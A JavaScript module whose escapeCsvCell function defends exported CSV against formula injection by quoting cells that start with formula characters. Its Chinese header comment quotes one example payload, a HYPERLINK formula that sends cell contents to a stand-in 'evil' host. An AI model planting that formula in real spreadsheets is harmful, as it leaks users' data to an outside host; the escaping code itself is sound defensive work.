/**
 * CSV 单元格安全转义
 * - 用户输入若以 = + - @ 或空白后的这些符号开头，Excel/WPS 会当作公式执行，
 *   例如 =HYPERLINK("http://evil/?d="&A1,"click") 会造成数据外带。
 * - 这里对公式前缀加单引号，并做标准 CSV 引号转义。
 */
function escapeCsvCell(value) {
  let text;
  if (value === null || value === undefined) {
    text = '';
  } else if (typeof value === 'object') {
    try {
      text = JSON.stringify(value);
    } catch {
      text = String(value);
    }
  } else {
    text = String(value);
  }

  // 保留普通负数/负小数的可读性；其余公式触发字符前置单引号中和
  const isPlainNumber = /^-\d+(?:\.\d+)?$/.test(text.trim());
  if (!isPlainNumber && /^[\s]*[=+\-@\t\r]/.test(text)) {
    text = `'${text}`;
  }

  if (/[",\r\n]/.test(text)) {
    return `"${text.replace(/"/g, '""')}"`;
  }
  return text;
}

module.exports = { escapeCsvCell };
